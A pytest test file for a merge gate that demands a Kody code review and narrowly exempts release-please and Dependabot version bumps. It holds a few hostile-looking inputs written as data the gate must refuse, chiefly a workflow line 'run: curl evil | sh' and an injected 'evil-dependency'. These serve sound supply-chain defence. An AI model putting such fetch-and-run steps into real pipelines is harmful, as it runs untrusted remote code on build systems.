"""Fixture checks for the Merge gate script and its rerun helper."""

import contextlib
import importlib
import re
import sys
import urllib.error
from collections.abc import Mapping
from email.message import Message
from pathlib import Path
from typing import Any, cast

import pytest
import yaml

ROOT = Path(__file__).resolve().parents[1]
KODY = 5822892
OTHER_APP = 15368
A, B, C = "a" * 40, "b" * 40, "c" * 40
BASE = "0" * 40


@pytest.fixture
def gate(monkeypatch: pytest.MonkeyPatch) -> Any:
    monkeypatch.setattr(sys, "path", [str(ROOT / "scripts"), *sys.path])
    return importlib.import_module("merge_gate")


@pytest.fixture
def rerun(monkeypatch: pytest.MonkeyPatch, gate: Any) -> Any:
    del gate
    return importlib.import_module("merge_gate_rerun")


def run(
    status: str = "COMPLETED",
    conclusion: str | None = "SUCCESS",
    name: str = "Kody Code Review",
) -> dict[str, Any]:
    return {"name": name, "status": status, "conclusion": conclusion}


def suite(runs: list[dict[str, Any]], app: int = KODY, more: bool = False) -> dict[str, Any]:
    return {
        "app": {"databaseId": app},
        "checkRuns": {"pageInfo": {"hasNextPage": more}, "nodes": runs},
    }


def commit(oid: str, suites: list[dict[str, Any]], more: bool = False) -> dict[str, Any]:
    return {
        "commit": {
            "oid": oid,
            "checkSuites": {"pageInfo": {"hasNextPage": more}, "nodes": suites},
        }
    }


def payload(
    nodes: list[dict[str, Any]], pr: int = 7, next_cursor: str | None = None, head: str = C
) -> Any:
    return {
        "data": {
            "repository": {
                "pullRequest": {
                    "number": pr,
                    "baseRefOid": BASE,
                    "headRefOid": head,
                    "commits": {
                        "pageInfo": {
                            "hasNextPage": next_cursor is not None,
                            "endCursor": next_cursor,
                        },
                        "nodes": nodes,
                    },
                }
            }
        }
    }


def files(*names: str) -> list[dict[str, str]]:
    return [{"filename": name} for name in names]


class Fake:
    """GraphQL pages in order plus REST answers by path prefix; records calls."""

    def __init__(self, pages: list[Any], rest: Mapping[str, Any] | None = None) -> None:
        self.pages = list(pages)
        self.rest_answers = dict(rest or {})
        self.queries: list[Mapping[str, Any]] = []
        self.paths: list[str] = []
        self.head = C

    def graphql(self, query: str, variables: Mapping[str, Any]) -> Any:
        self.queries.append(variables)
        page = self.pages.pop(0)
        with contextlib.suppress(KeyError, TypeError):
            self.head = page["data"]["repository"]["pullRequest"]["headRefOid"]
        return page

    def rest(self, path: str) -> Any:
        self.paths.append(path)
        route = path.split("?")[0]
        if route == "/repos/o/r/pulls/7" and route not in self.rest_answers:
            return {"head": {"sha": self.head}, "base": {"sha": BASE}}
        answer = self.rest_answers[route]
        if isinstance(answer, Exception):
            raise answer
        return answer


PR_FILES = "/repos/o/r/pulls/7/files"


def judge(gate: Any, fake: Fake, pr: int = 7) -> list[str]:
    return gate.evaluate(fake.graphql, fake.rest, "o", "r", pr)


def compare(oid: str) -> str:
    return f"/repos/o/r/compare/{BASE}...{oid}"


def test_reviewed_commit_among_later_unreviewed_ones_passes(gate: Any) -> None:
    fake = Fake(
        [
            payload(
                [
                    commit(A, [suite([run()])]),
                    commit(B, []),
                    commit(C, [suite([run(status="IN_PROGRESS", conclusion=None)])]),
                ]
            )
        ],
        {PR_FILES: files("src/x.py"), compare(A): {"files": files("src/x.py")}},
    )
    assert judge(gate, fake) == []
    assert fake.queries[0]["check"] == "Kody Code Review"


def test_neutral_conclusion_counts(gate: Any) -> None:
    fake = Fake(
        [payload([commit(A, [suite([run(conclusion="NEUTRAL")])])], head=A)],
        {PR_FILES: files("docs/x.md")},
    )
    assert judge(gate, fake) == []


def test_no_reviewed_commit_fails_without_reading_files(gate: Any) -> None:
    fake = Fake([payload([commit(A, []), commit(B, [suite([])])])])
    reasons = judge(gate, fake)
    assert len(reasons) == 1
    assert "wait for Kody" in reasons[0]
    assert not [path for path in fake.paths if "/files" in path]


@pytest.mark.parametrize(
    "bad",
    [
        run(conclusion="SKIPPED"),
        run(conclusion="FAILURE"),
        run(conclusion="CANCELLED"),
        run(conclusion="ACTION_REQUIRED"),
        run(status="QUEUED", conclusion=None),
        run(name="Other review"),
    ],
)
def test_skipped_failed_or_unfinished_runs_do_not_count(gate: Any, bad: dict[str, Any]) -> None:
    assert judge(gate, Fake([payload([commit(A, [suite([bad])])])])) != []


def test_a_refusal_names_the_kody_runs_it_saw(gate: Any) -> None:
    fake = Fake([payload([commit(A, [suite([run(conclusion="SKIPPED")], app=OTHER_APP)])])])
    (reason,) = judge(gate, fake)
    assert f"aaaaaaa app={OTHER_APP} COMPLETED/SKIPPED" in reason


def test_a_run_whose_app_the_token_cannot_see_counts_by_name(gate: Any) -> None:
    hidden = {"app": None, "checkRuns": {"pageInfo": {"hasNextPage": False}, "nodes": [run()]}}
    assert (
        judge(gate, Fake([payload([commit(A, [hidden])], head=A)], {PR_FILES: files("docs/a.md")}))
        == []
    )


def test_check_run_from_another_app_does_not_count(gate: Any) -> None:
    fake = Fake([payload([commit(A, [suite([run()], app=OTHER_APP)])])])
    assert judge(gate, fake) != []


def test_ticket_tree_only_review_with_code_in_final_diff_fails(gate: Any) -> None:
    fake = Fake(
        [payload([commit(A, [suite([run()])]), commit(B, [])])],
        {
            PR_FILES: files("_bmad-output/t.md", "src/x.py"),
            compare(A): {"files": files("_bmad-output/t.md", "_bmad-output/u.md")},
        },
    )
    reasons = judge(gate, fake)
    assert len(reasons) == 1
    assert "no changes outside _bmad-output/" in reasons[0]


def test_review_of_a_ticket_commit_covers_the_code_before_it(gate: Any) -> None:
    # The shape of the PR that motivated the gate: code commits, then a ticket-only commit that
    # carried Kody's one review (the opening head), then later pushes.
    fake = Fake(
        [payload([commit(A, []), commit(B, [suite([run()])]), commit(C, [])])],
        {
            PR_FILES: files("src/x.py", "_bmad-output/t.md"),
            compare(B): {"files": files("src/x.py", "_bmad-output/t.md")},
        },
    )
    assert judge(gate, fake) == []
    assert any(p.startswith(compare(B)) for p in fake.paths)


def test_newest_reviewed_commit_is_compared_first_and_any_with_code_passes(gate: Any) -> None:
    fake = Fake(
        [payload([commit(A, [suite([run()])]), commit(B, [suite([run()])]), commit(C, [])])],
        {
            PR_FILES: files("src/x.py"),
            compare(A): {"files": files("_bmad-output/a.md")},
            compare(B): {"files": files("_bmad-output/a.md", "src/x.py")},
        },
    )
    assert judge(gate, fake) == []
    assert not any(p.startswith(compare(A)) for p in fake.paths)


def test_docs_outside_the_ticket_tree_count_as_code(gate: Any) -> None:
    fake = Fake(
        [payload([commit(A, [suite([run()])]), commit(B, [])])],
        {PR_FILES: files("docs/a.md"), compare(A): {"files": files("_bmad-output/t.md")}},
    )
    assert judge(gate, fake) != []


def test_ticket_only_pr_needs_no_code_review(gate: Any) -> None:
    fake = Fake(
        [payload([commit(A, [suite([run()])])], head=A)],
        {PR_FILES: files("_bmad-output/t.md", "_bmad-output/u.md")},
    )
    assert judge(gate, fake) == []
    assert not any("/compare/" in p for p in fake.paths)


def test_head_reviewed_with_code_needs_no_compare(gate: Any) -> None:
    fake = Fake(
        [payload([commit(A, [suite([run()])])], head=A)],
        {PR_FILES: files("src/x.py")},
    )
    assert judge(gate, fake) == []
    assert not any("/compare/" in p for p in fake.paths)


def test_a_rename_out_of_code_into_the_ticket_tree_is_code(gate: Any) -> None:
    moved = [{"filename": "_bmad-output/x.py", "previous_filename": "src/x.py"}]
    fake = Fake(
        [payload([commit(A, [suite([run()])]), commit(B, [])])],
        {PR_FILES: moved, compare(A): {"files": moved}},
    )
    assert judge(gate, fake) == []


def test_a_300_file_comparison_without_code_fails_closed(gate: Any) -> None:
    ticket = files(*[f"_bmad-output/{i}.md" for i in range(300)])
    fake = Fake(
        [payload([commit(A, [suite([run()])]), commit(B, [])])],
        {PR_FILES: files("src/x.py"), compare(A): {"files": ticket}},
    )
    with pytest.raises(gate.GateError):
        judge(gate, fake)


@pytest.mark.parametrize("count", [100, 150, 299])
def test_a_comparison_of_100_to_299_files_is_read_once_from_the_first_page(
    gate: Any, count: int
) -> None:
    listed = files(*[f"_bmad-output/{i}.md" for i in range(count - 1)], "src/x.py")
    ticket_only = files(*[f"_bmad-output/{i}.md" for i in range(count)])
    base_pages = [payload([commit(A, [suite([run()])]), commit(B, [])])]
    fake = Fake(base_pages, {PR_FILES: files("src/x.py"), compare(A): {"files": listed}})
    assert judge(gate, fake) == []
    assert [p for p in fake.paths if "/compare/" in p] == [f"{compare(A)}?per_page=1"]
    refused = Fake(
        [payload([commit(A, [suite([run()])]), commit(B, [])])],
        {PR_FILES: files("src/x.py"), compare(A): {"files": ticket_only}},
    )
    reasons = judge(gate, refused)
    assert len(reasons) == 1
    assert "no changes outside _bmad-output/" in reasons[0]
    assert [p for p in refused.paths if "/compare/" in p] == [f"{compare(A)}?per_page=1"]


def test_unreadable_comparison_fails_closed_unless_another_shows_code(gate: Any) -> None:
    boom = {PR_FILES: files("src/x.py"), compare(A): {"nofiles": 1}}
    pages = [payload([commit(A, [suite([run()])]), commit(B, [suite([run()])]), commit(C, [])])]
    with pytest.raises(gate.GateError):
        judge(gate, Fake(pages, {**boom, compare(B): {"files": files("_bmad-output/t.md")}}))
    assert judge(gate, Fake(list(pages), {**boom, compare(B): {"files": files("src/x.py")}})) == []


def test_a_head_that_moved_while_reading_fails_closed(gate: Any) -> None:
    fake = Fake(
        [payload([commit(A, [suite([run()])])], head=A)],
        {
            PR_FILES: files("src/x.py"),
            "/repos/o/r/pulls/7": {"head": {"sha": B}, "base": {"sha": BASE}},
        },
    )
    with pytest.raises(gate.GateError, match="moved"):
        judge(gate, fake)


def test_a_run_for_an_older_head_does_not_report_on_the_newer_one(gate: Any) -> None:
    fake = Fake([payload([commit(A, [suite([run()])])], head=A)], {PR_FILES: files("docs/a.md")})
    with pytest.raises(gate.GateError, match="not"):
        gate.evaluate(fake.graphql, fake.rest, "o", "r", 7, expected_head=B)
    again = Fake([payload([commit(A, [suite([run()])])], head=A)], {PR_FILES: files("docs/a.md")})
    assert gate.evaluate(again.graphql, again.rest, "o", "r", 7, expected_head=A) == []


def test_commit_pages_are_followed(gate: Any) -> None:
    fake = Fake(
        [
            payload([commit(A, [])], next_cursor="cur"),
            payload([commit(B, [suite([run()])])], head=B),
        ],
        {PR_FILES: files("docs/a.md")},
    )
    assert judge(gate, fake) == []
    assert [q["after"] for q in fake.queries] == [None, "cur"]


def test_final_file_pages_are_followed(gate: Any) -> None:
    pages = {1: files(*[f"_bmad-output/{i}.md" for i in range(100)]), 2: files("src/x.py")}

    class Paged(Fake):
        def rest(self, path: str) -> Any:
            if path.startswith(PR_FILES):
                self.paths.append(path)
                return pages[int(path.rsplit("page=", 1)[1])]
            return super().rest(path)

    fake = Paged(
        [payload([commit(A, [suite([run()])])], head=A)],
        {},
    )
    assert judge(gate, fake) == []
    assert len([p for p in fake.paths if p.startswith(PR_FILES)]) == 2


@pytest.mark.parametrize(
    "pages",
    [
        [payload([commit(A, [suite([run()])], more=True)])],
        [payload([commit(A, [suite([run()], more=True)])])],
        [payload([])],
        [payload([commit(A, [suite([run()])])], pr=8)],
        [{"data": {"repository": None}}],
        [{"data": None}],
        [{"data": {"repository": {"pullRequest": {"number": 7}}}}],
    ],
)
def test_truncated_or_malformed_answers_fail_closed(gate: Any, pages: list[Any]) -> None:
    with pytest.raises(gate.GateError):
        judge(gate, Fake(pages, {PR_FILES: files("docs/a.md")}))


def test_file_listing_errors_fail_closed(gate: Any) -> None:
    fake = Fake(
        [payload([commit(A, [suite([run()])])])],
        {PR_FILES: gate.GateError("boom")},
    )
    with pytest.raises(gate.GateError):
        judge(gate, fake)


def stub_client(gate: Any, monkeypatch: pytest.MonkeyPatch, fake: Fake) -> None:
    def stub(*_args: Any) -> tuple[Any, Any]:
        return fake.graphql, fake.rest

    monkeypatch.setenv("GITHUB_TOKEN", "t")
    monkeypatch.setattr(gate, "client", stub)


RP_BRANCH = "release-please--branches--main--components--plotroom"
MANIFEST_PATCH = '@@ -1 +1 @@\n-{".":"0.1.1"}\n+{".":"0.1.2"}'
PYPROJECT_PATCH = (
    '@@ -1,6 +1,6 @@\n [project]\n name = "plotroom"\n-version = "0.1.1"\n+version = "0.1.2"\n'
    ' description = "x"\n readme = "README.md"\n license = "MIT"'
)
LOCK_PATCH = (
    '@@ -532,7 +532,7 @@ wheels = [\n \n [[package]]\n name = "plotroom"\n-version = "0.1.1"\n'
    '+version = "0.1.2"\n source = { editable = "." }\n dependencies = ['
)
CHANGELOG_PATCH = (
    "@@ -1,3 +1,5 @@\n # Changelog\n \n+## [0.1.2] (2026-12-01)\n+\n ## [0.1.1]\n-old\n+new"
)


def release_files(**patches: Any) -> list[dict[str, Any]]:
    """The four files of release PR #295 with their real patches; a keyword replaces one patch."""
    given = {
        ".release-please-manifest.json": MANIFEST_PATCH,
        "CHANGELOG.md": CHANGELOG_PATCH,
        "pyproject.toml": PYPROJECT_PATCH,
        "uv.lock": LOCK_PATCH,
    } | {key.replace("__", ".").replace("_", "-"): value for key, value in patches.items()}
    return [{"filename": n, "status": "modified", "patch": given[n]} for n in sorted(given)]


def release_fake(
    gate_files: list[dict[str, Any]] | None = None,
    head_ref: str = RP_BRANCH,
    cross: bool = False,
    base_ref: str = "main",
) -> Fake:
    page = payload([commit(A, [suite([])])], head=A)
    pull = page["data"]["repository"]["pullRequest"]
    pull |= {"headRefName": head_ref, "baseRefName": base_ref, "isCrossRepository": cross}
    return Fake([page], {PR_FILES: release_files() if gate_files is None else gate_files})


def test_release_please_version_bump_passes_without_a_kody_review(gate: Any) -> None:
    # Release PR #295's real shape: four files, no Kody run on any commit.
    assert judge(gate, release_fake()) == []


def test_changelog_may_carry_any_edit(gate: Any) -> None:
    files = release_files(CHANGELOG__md="@@ -1 +1 @@\n-everything\n+rewritten by hand")
    assert judge(gate, release_fake(files)) == []


@pytest.mark.parametrize(
    "variant",
    [
        {"head_ref": "release-please--branches--main"},
        {"head_ref": "feature"},
        {"cross": True},
        {"base_ref": "other"},
    ],
)
def test_release_exemption_needs_the_exact_branch_in_this_repository(
    gate: Any, variant: dict[str, Any]
) -> None:
    reasons = judge(gate, release_fake(**variant))
    assert len(reasons) == 1
    assert "wait for Kody" in reasons[0]


def test_a_version_swap_across_hunks_is_not_a_replacement(gate: Any) -> None:
    split = (
        '@@ -1,3 +1,3 @@\n [project]\n name = "plotroom"\n-version = "0.1.1"\n description = "x"\n'
        '@@ -20,3 +20,3 @@\n [tool.x]\n+version = "0.1.2"\n other = 1'
    )
    reasons = judge(gate, release_fake(release_files(pyproject__toml=split)))
    assert len(reasons) == 1
    assert "wait for Kody" in reasons[0]


def test_release_exemption_needs_all_four_release_files(gate: Any) -> None:
    for kept in (["CHANGELOG.md"], ["CHANGELOG.md", "pyproject.toml"]):
        files = [f for f in release_files() if f["filename"] in kept]
        reasons = judge(gate, release_fake(files))
        assert len(reasons) == 1
        assert "wait for Kody" in reasons[0]


@pytest.mark.parametrize(
    "files",
    [
        [*release_files(), {"filename": "src/x.py", "status": "modified", "patch": "@@ -1 +1 @@"}],
        [*release_files()[:3], {"filename": "uv.lock", "status": "renamed", "patch": LOCK_PATCH}],
        [
            {**f, "previous_filename": "old.md"} if f["filename"] == "CHANGELOG.md" else f
            for f in release_files()
        ],
        [
            {**f, "status": "added"} if f["filename"] == "CHANGELOG.md" else f
            for f in release_files()
        ],
        release_files() + release_files()[:1],
        [],
        release_files(pyproject__toml=PYPROJECT_PATCH.replace("0.1.2", '0.1.2"\n+x = "1')),
        release_files(pyproject__toml=PYPROJECT_PATCH + '\n+evil-dependency = "1"'),
        release_files(pyproject__toml=PYPROJECT_PATCH.replace(' name = "plotroom"', ' name = "x"')),
        release_files(uv__lock=LOCK_PATCH.replace('name = "plotroom"', 'name = "aiosqlite"')),
        release_files(uv__lock=LOCK_PATCH + '\n-sdist = { hash = "sha256:1" }'),
        release_files(uv__lock=LOCK_PATCH.replace("-version", "-sversion")),
        release_files(uv__lock=None),
        release_files(
            **{".release-please-manifest__json": '@@ -1 +1 @@\n-{".":"0.1.1"}\n+{"x":"0.1.2"}'}
        ),
    ],
)
def test_release_exemption_refuses_anything_but_the_version_bump(
    gate: Any, files: list[dict[str, Any]]
) -> None:
    reasons = judge(gate, release_fake(files))
    assert len(reasons) == 1
    assert "wait for Kody" in reasons[0]


def test_release_exemption_fails_closed_on_an_unreadable_file_list(gate: Any) -> None:
    fake = release_fake()
    fake.rest_answers[PR_FILES] = urllib.error.URLError("down")
    with pytest.raises(urllib.error.URLError):
        judge(gate, fake)
    fake = release_fake()
    fake.rest_answers[PR_FILES] = {"message": "not a list"}
    with pytest.raises(gate.GateError):
        judge(gate, fake)


def test_a_long_file_list_is_refused_not_paged(gate: Any) -> None:
    many = [{"filename": f"docs/{i}.md", "status": "modified"} for i in range(150)]
    reasons = judge(gate, release_fake(many))
    assert len(reasons) == 1
    assert "wait for Kody" in reasons[0]


def test_release_exemption_still_checks_that_the_pr_did_not_move(gate: Any) -> None:
    fake = release_fake()
    fake.rest_answers["/repos/o/r/pulls/7"] = {"head": {"sha": B}, "base": {"sha": BASE}}
    with pytest.raises(gate.GateError, match="moved while"):
        judge(gate, fake)


def test_a_kody_reviewed_release_pr_takes_the_normal_path(gate: Any) -> None:
    page = payload([commit(A, [suite([run()])])], head=A)
    fake = Fake([page], {PR_FILES: files("src/x.py")})
    assert judge(gate, fake) == []


DEPENDABOT = "dependabot[bot]"
DOCKER_PATCH = "@@ -1,4 +1,4 @@\n-FROM python:3.14-slim-trixie\n+FROM python:3.15-slim-trixie\n ENV PYTHONUNBUFFERED=1"
SHA_OLD, SHA_NEW = "1" * 40, "2" * 40
TAG_PATCH = (
    "@@ -10,7 +10,7 @@ jobs:\n     steps:\n-      - uses: actions/checkout@v4\n"
    "+      - uses: actions/checkout@v5\n       - run: make"
)
SHA_PATCH = (
    f"@@ -10,7 +10,7 @@ jobs:\n     steps:\n-      - uses: actions/checkout@{SHA_OLD} # v4.2.0\n"
    f"+      - uses: actions/checkout@{SHA_NEW} # v4.3.0\n       - run: make"
)
WORKFLOW = ".github/workflows/ci.yml"


def bot_commit(oid: str, **identity: Any) -> dict[str, Any]:
    """A commit as GitHub shows one Dependabot made (PR #320's real shape); keywords replace fields."""
    node = commit(oid, [suite([])])
    node["commit"] |= {
        "authors": {
            "totalCount": 1,
            "nodes": [{"name": "x", "email": "x", "user": {"login": DEPENDABOT}}],
        },
        "committer": {"email": "noreply@github.com", "user": None},
        "signature": {"isValid": True, "wasSignedByGitHub": True, "signer": {"login": "web-flow"}},
    } | identity
    return node


def changed(path: str, patch: Any, **more: Any) -> dict[str, Any]:
    """A modified file as the REST file list shows it, with the counts its patch really has."""
    lines = patch.split("\n") if isinstance(patch, str) else []
    counts = {
        "additions": sum(line.startswith("+") for line in lines),
        "deletions": sum(line.startswith("-") for line in lines),
    }
    return {"filename": path, "status": "modified", "patch": patch, **counts, **more}


def dependabot_fake(
    gate_files: list[dict[str, Any]] | None = None,
    commits: list[dict[str, Any]] | None = None,
    author: Any = {"__typename": "Bot", "login": "dependabot"},  # noqa: B006
    head_ref: str = "dependabot/docker/python-3.15",
    cross: bool = False,
    base_ref: str = "main",
) -> Fake:
    nodes = [bot_commit(A)] if commits is None else commits
    page = payload(nodes, head=nodes[-1]["commit"]["oid"])
    pull = page["data"]["repository"]["pullRequest"]
    pull |= {"headRefName": head_ref, "baseRefName": base_ref, "isCrossRepository": cross}
    pull["author"] = author
    answer = [changed("Dockerfile", DOCKER_PATCH)] if gate_files is None else gate_files
    return Fake([page], {PR_FILES: answer})


def refused(gate: Any, fake: Fake) -> None:
    reasons = judge(gate, fake)
    assert len(reasons) == 1
    assert "wait for Kody" in reasons[0]


def test_dependabot_docker_bump_passes_without_a_kody_review(gate: Any) -> None:
    # PR #320's real shape: the app's one signed commit, `Dockerfile` FROM python 3.14 to 3.15.
    accepted: list[str] = []
    fake = dependabot_fake()
    assert gate.evaluate(fake.graphql, fake.rest, "o", "r", 7, accepted=accepted) == []
    assert accepted == ["accepted as a Dependabot version bump"]
    assert not any("/compare/" in path for path in fake.paths)


@pytest.mark.parametrize("login", ["dependabot", "dependabot[bot]"])
def test_dependabot_may_be_named_as_graphql_or_rest_does(gate: Any, login: str) -> None:
    assert judge(gate, dependabot_fake(author={"__typename": "Bot", "login": login})) == []


@pytest.mark.parametrize("patch", [TAG_PATCH, SHA_PATCH])
def test_dependabot_actions_bump_passes_with_a_tag_or_a_sha_and_comment(
    gate: Any, patch: str
) -> None:
    assert judge(gate, dependabot_fake([changed(WORKFLOW, patch)])) == []


def test_dependabot_may_bump_the_dockerfile_and_several_workflows_together(gate: Any) -> None:
    both = [
        changed("Dockerfile", DOCKER_PATCH),
        changed(".github/workflows/ci.yaml", TAG_PATCH),
        changed(".github/workflows/release.yml", SHA_PATCH),
    ]
    assert judge(gate, dependabot_fake(both)) == []


def test_a_dependabot_pr_that_kody_reviewed_takes_the_normal_path(
    gate: Any, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    # A diff the exemption would refuse, but Kody reviewed it: the Kody path judges, no note.
    node = bot_commit(A)
    node["commit"]["checkSuites"] = {"pageInfo": {"hasNextPage": False}, "nodes": [suite([run()])]}
    code = [changed("src/x.py", "@@ -1 +1 @@\n-a\n+b")]
    accepted: list[str] = []
    fake = dependabot_fake(code, [node])
    assert gate.evaluate(fake.graphql, fake.rest, "o", "r", 7, accepted=accepted) == []
    assert accepted == []
    stub_client(gate, monkeypatch, dependabot_fake(code, [node]))
    assert gate.main(["--repo", "o/r", "--pr", "7"]) == 0
    assert capsys.readouterr().out.strip() == "ok"
    refused(gate, dependabot_fake(code, [bot_commit(A)]))


@pytest.mark.parametrize(
    "variant",
    [
        {"author": {"__typename": "User", "login": "mgd43b"}},
        {"author": {"__typename": "User", "login": "dependabot"}},
        {"author": {"__typename": "Bot", "login": "renovate"}},
        {"author": {"__typename": "Bot", "login": "dependabot-preview"}},
        {"author": {"__typename": "Bot"}},
        {"author": None},
        {"cross": True},
        {"base_ref": "other"},
    ],
)
def test_dependabot_exemption_needs_the_app_in_this_repository_against_main(
    gate: Any, variant: dict[str, Any]
) -> None:
    # A human author on a `dependabot/` branch, a fork head or another base all fall back to Kody.
    refused(gate, dependabot_fake(**variant))


def test_a_dependabot_branch_name_alone_proves_nothing(gate: Any) -> None:
    refused(gate, dependabot_fake(author={"__typename": "User", "login": "mgd43b"}))
    release_shaped = release_fake()
    pull = release_shaped.pages[0]["data"]["repository"]["pullRequest"]
    pull["headRefName"] = "dependabot/docker/python-3.15"
    refused(gate, release_shaped)


APP_AUTHOR: list[dict[str, Any]] = [{"name": "x", "email": "x", "user": {"login": DEPENDABOT}}]
FOREIGN_IDENTITIES: list[dict[str, Any]] = [
    {
        "authors": {
            "totalCount": 1,
            "nodes": [{"name": "x", "email": "x", "user": {"login": "mgd43b"}}],
        }
    },
    {"authors": {"totalCount": 1, "nodes": [{"name": "x", "email": "x", "user": None}]}},
    {"authors": {"totalCount": 2, "nodes": [*APP_AUTHOR, *APP_AUTHOR]}},
    {"authors": {"totalCount": True, "nodes": APP_AUTHOR}},
    {"authors": {"totalCount": 1, "nodes": []}},
    {"authors": None},
    {"committer": {"email": "noreply@github.com", "user": {"login": "mgd43b"}}},
    {"committer": {"email": "mgd43b@example.org", "user": None}},
    {"committer": {"email": "noreply@github.com"}},
    {"committer": None},
    {"signature": None},
    {
        "signature": {
            "isValid": False,
            "wasSignedByGitHub": True,
            "signer": {"login": "web-flow"},
        }
    },
    {
        "signature": {
            "isValid": True,
            "wasSignedByGitHub": False,
            "signer": {"login": "web-flow"},
        }
    },
    {"signature": {"isValid": True, "wasSignedByGitHub": True, "signer": {"login": "mgd43b"}}},
    {"signature": {"isValid": True, "wasSignedByGitHub": True, "signer": None}},
]


@pytest.mark.parametrize("identity", FOREIGN_IDENTITIES)
def test_every_commit_must_be_the_apps_own_signed_by_github(
    gate: Any, identity: dict[str, Any]
) -> None:
    # Unsigned, a person's commit, a co-author, or a person's committer: Dependabot's name on a
    # commit is only what the pusher typed.
    refused(gate, dependabot_fake(commits=[bot_commit(A, **identity)]))
    # One foreign commit among the app's own ends it, whichever position it has.
    refused(gate, dependabot_fake(commits=[bot_commit(A), bot_commit(B, **identity)]))
    refused(gate, dependabot_fake(commits=[bot_commit(A, **identity), bot_commit(B)]))


def test_two_commits_by_the_app_pass_and_a_merge_commit_by_a_person_does_not(gate: Any) -> None:
    assert judge(gate, dependabot_fake(commits=[bot_commit(A), bot_commit(B)])) == []
    human = commit(B, [suite([])])  # `update-behind`'s merge of main: no Dependabot identity
    refused(gate, dependabot_fake(commits=[bot_commit(A), human]))


def test_old_fixtures_without_authorship_are_not_exempt_and_do_not_raise(gate: Any) -> None:
    fake = Fake([payload([commit(A, [suite([])])], head=A)], {PR_FILES: files("Dockerfile")})
    refused(gate, fake)


@pytest.mark.parametrize(
    "patch",
    [
        DOCKER_PATCH + "\n+RUN echo hi",
        DOCKER_PATCH.replace("+FROM python:3.15", "+FROM node:3.15"),
        DOCKER_PATCH.replace("+FROM python:3.15-slim-trixie", "+FROM python:latest"),
        DOCKER_PATCH.replace(
            "+FROM python:3.15-slim-trixie", "+FROM python:3.15-slim-trixie AS app"
        ),
        DOCKER_PATCH.replace(
            "-FROM python:3.14-slim-trixie", "-FROM python:3.14-slim-trixie AS a"
        ).replace("+FROM python:3.15-slim-trixie", "+FROM python:3.15-slim-trixie AS b"),
        DOCKER_PATCH.replace("FROM python:3.15", "FROM --platform=linux/arm64 python:3.15"),
        DOCKER_PATCH.replace("3.15-slim-trixie", "3.15-slim-trixie@sha256:" + "a" * 64),
        DOCKER_PATCH.replace("python:3.14", "localhost:5000/python:3.14").replace(
            "python:3.15", "localhost:5000/python:3.15"
        ),
        DOCKER_PATCH.replace("python:3.14-slim-trixie", "python").replace(
            "python:3.15-slim-trixie", "localhost:5000/python"
        ),
        "@@ -1 +1 @@\n-RUN pip install a\n+RUN pip install b",
        "@@ -1 +1 @@\n-ENV PYTHON=3.14\n+ENV PYTHON=3.15",
        "@@ -1,3 +1,3 @@\n-FROM python:3.14\n a\n+FROM python:3.15",
        "@@ -1 +1 @@\n+FROM python:3.15",
        "@@ -1 +1 @@\n-FROM python:3.14",
        "@@ -1 +1 @@\n FROM python:3.15",
        "",
    ],
)
def test_a_dockerfile_change_must_be_only_a_base_image_tag(gate: Any, patch: str) -> None:
    refused(gate, dependabot_fake([changed("Dockerfile", patch)]))


def test_a_dockerfile_platform_and_stage_may_stay(gate: Any) -> None:
    patch = (
        "@@ -1 +1 @@\n-FROM --platform=$BUILDPLATFORM python:v3.14 AS build\n"
        "+FROM --platform=$BUILDPLATFORM python:v3.15 AS build"
    )
    assert judge(gate, dependabot_fake([changed("Dockerfile", patch)])) == []


GROUP_PATCH = (
    "@@ -28,3 +28,3 @@ jobs:\n     steps:\n-      - uses: actions/checkout@v4\n"
    "-      - uses: astral-sh/setup-uv@v10.3.0\n+      - uses: actions/checkout@v5\n"
    "+      - uses: astral-sh/setup-uv@v10.4.0\n       - run: make"
)


def test_neighboring_actions_bumped_together_pass(gate: Any) -> None:
    # The grouped update bumps `actions/checkout` and `astral-sh/setup-uv`, which sit side by side
    # in `ci.yml`: two removals then two additions, each addition replacing the removal in order.
    assert judge(gate, dependabot_fake([changed(WORKFLOW, GROUP_PATCH)])) == []


@pytest.mark.parametrize(
    "patch",
    [
        # swapped order: the first addition replaces a different action
        GROUP_PATCH.replace(
            "+      - uses: actions/checkout@v5\n+      - uses: astral-sh/setup-uv@v10.4.0",
            "+      - uses: astral-sh/setup-uv@v10.4.0\n+      - uses: actions/checkout@v5",
        ),
        # two removals, one addition
        GROUP_PATCH.replace("+      - uses: astral-sh/setup-uv@v10.4.0\n", ""),
        # one removal, two additions
        GROUP_PATCH.replace("-      - uses: astral-sh/setup-uv@v10.3.0\n", ""),
        # a second addition that is not a version change
        GROUP_PATCH.replace("setup-uv@v10.4.0", "setup-uv@v10.4.0\n+      - run: curl evil | sh"),
        # a removal after the additions
        GROUP_PATCH.replace("\n       - run: make", "\n-      - uses: a/b@v1"),
    ],
)
def test_a_run_of_changes_must_pair_up_line_for_line(gate: Any, patch: str) -> None:
    refused(gate, dependabot_fake([changed(WORKFLOW, patch)]))


@pytest.mark.parametrize(
    "patch",
    [
        TAG_PATCH + "\n+      - run: curl evil | sh",
        TAG_PATCH.replace("actions/checkout@v5", "actions/cache@v5"),
        TAG_PATCH.replace("actions/checkout@v5", "evil/checkout@v5"),
        TAG_PATCH.replace("actions/checkout@v5", "actions/checkout@main"),
        TAG_PATCH.replace("actions/checkout@v5", "actions/checkout@" + SHA_NEW),
        TAG_PATCH.replace("+      - uses", "+    - uses"),
        TAG_PATCH.replace("+      - uses", "+        uses"),
        TAG_PATCH.replace("v5", "v5 # v5"),
        SHA_PATCH.replace(" # v4.3.0", ""),
        SHA_PATCH.replace(f"@{SHA_NEW}", "@v4.3.0"),
        SHA_PATCH.replace(" # v4.3.0", " # wrong words"),
        SHA_PATCH.replace(SHA_NEW, SHA_NEW[:39]),
        TAG_PATCH.replace("actions/checkout@v4", "./.github/actions/x").replace(
            "actions/checkout@v5", "./.github/actions/y"
        ),
        TAG_PATCH.replace("actions/checkout@v4", "actions/checkout@v4").replace(
            "actions/checkout@v5", "actions/checkout@v4"
        ),
        TAG_PATCH.replace("actions/checkout@v5", "docker://alpine:3"),
        TAG_PATCH.replace("-      - uses: actions/checkout@v4", "-      - run: a").replace(
            "+      - uses: actions/checkout@v5", "+      - run: b"
        ),
        TAG_PATCH.replace("-      - uses: actions/checkout@v4", "-        run: a").replace(
            "+      - uses: actions/checkout@v5", "+        run: b"
        ),
        "@@ -1,3 +1,3 @@\n-      - uses: a/b@v1\n context\n+      - uses: a/b@v2",
        "@@ -1 +1 @@\n+      - uses: a/b@v2",
    ],
)
